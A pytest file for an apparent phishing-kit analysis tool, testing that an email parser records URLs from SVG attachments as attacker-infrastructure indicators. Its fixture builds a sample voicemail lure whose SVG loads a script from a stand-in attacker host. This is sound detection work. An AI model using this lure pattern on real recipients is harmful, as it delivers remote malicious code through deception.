"""``parse_eml`` on a lure whose SVG attachment loads a remote script.

SVG attachments that pull a loader script are a common EML lure.  The
step records each URL such an SVG references as an indicator.  It used
to name a type that doesn't exist (``IndicatorType.URL``); the step's
catch-all swallowed the AttributeError and returned early, so the whole
EML parse was lost: no header indicators, and the saved attachments
were never handed to the later steps.  The URLs are now filed as
``c2_url``, the type for attacker infrastructure URLs.
"""

from __future__ import annotations

import uuid
from collections import Counter
from email.message import EmailMessage
from pathlib import Path

import pytest
from sqlalchemy import create_engine, select
from sqlalchemy.orm import Session
from sqlalchemy.pool import StaticPool

from darla.config import get_settings
from darla.models import Base
from darla.models.indicator import Indicator
from darla.models.kit import Kit, KitStatus
from darla.models.monitored_domain import MonitoredDomain
from darla.models.victim import KitVictim, Victim
from darla.tasks import chain as chain_module

LOADER_URL = "https://cdn.attacker.test/loader.js"
LURE_SVG = f"""<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10">
  <script src="{LOADER_URL}"/>
</svg>"""


@pytest.fixture()
def engine():
    engine = create_engine(
        "sqlite://",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    Base.metadata.create_all(engine, tables=[
        Kit.__table__,
        Indicator.__table__,
        MonitoredDomain.__table__,
        Victim.__table__,
        KitVictim.__table__,
    ])
    yield engine
    engine.dispose()


@pytest.fixture()
def eml_kit(engine, tmp_path) -> tuple[uuid.UUID, Path]:
    msg = EmailMessage()
    msg["From"] = "IT Service Desk <it-desk@evil-sender.test>"
    msg["To"] = "jordan@corp.test"
    msg["Subject"] = "Voicemail received"
    msg.set_content("You have a new voicemail. Open the attachment to play it.")
    msg.add_attachment(
        LURE_SVG.encode(), maintype="image", subtype="svg+xml", filename="voicemail.svg",
    )
    eml_path = tmp_path / "lure.eml"
    eml_path.write_bytes(bytes(msg))

    kit = Kit(
        id=uuid.uuid4(),
        source_url="file://lure.eml",
        local_path=str(eml_path),
        status=KitStatus.ANALYZING,
        chain_depth=0,
    )
    with Session(engine) as db:
        db.add(kit)
        db.commit()
        return kit.id, eml_path


def _run_parse_eml(monkeypatch, engine, tmp_path, kit_id, eml_path) -> dict:
    settings = get_settings().model_copy(
        update={"kit_extract_dir": str(tmp_path / "extracted")},
    )
    monkeypatch.setattr(chain_module, "get_settings", lambda: settings)
    monkeypatch.setattr(chain_module, "get_sync_db", lambda: Session(engine))
    # Postgres-only upsert; the analysis-result row isn't under test here.
    monkeypatch.setattr(chain_module, "upsert_analysis_result", lambda db, **kw: None)
    return chain_module.parse_eml.run(
        {"kit_id": str(kit_id), "filepath": str(eml_path)},
    )


def _indicators(engine, kit_id) -> Counter:
    with Session(engine) as db:
        rows = db.execute(
            select(Indicator.type, Indicator.value, Indicator.context)
            .where(Indicator.kit_id == kit_id)
        ).all()
    return Counter((str(t), v, c) for t, v, c in rows)


def test_svg_script_urls_are_saved_as_c2_urls(monkeypatch, engine, tmp_path, eml_kit):
    kit_id, eml_path = eml_kit

    out = _run_parse_eml(monkeypatch, engine, tmp_path, kit_id, eml_path)

    # The step finished: it hands the saved attachments to later steps.
    assert out.get("extract_dir"), out
    found = _indicators(engine, kit_id)
    assert found[("c2_url", LOADER_URL, "svg_script_reference")] == 1, found
    # ...and the header indicators from the same step were kept.
    assert found[("email", "it-desk@evil-sender.test", "eml_from_header")] == 1, found


def test_parsing_the_same_eml_again_adds_nothing(monkeypatch, engine, tmp_path, eml_kit):
    kit_id, eml_path = eml_kit

    _run_parse_eml(monkeypatch, engine, tmp_path, kit_id, eml_path)
    first = _indicators(engine, kit_id)
    assert first, "the first parse should have saved indicators"
    _run_parse_eml(monkeypatch, engine, tmp_path, kit_id, eml_path)

    assert _indicators(engine, kit_id) == first
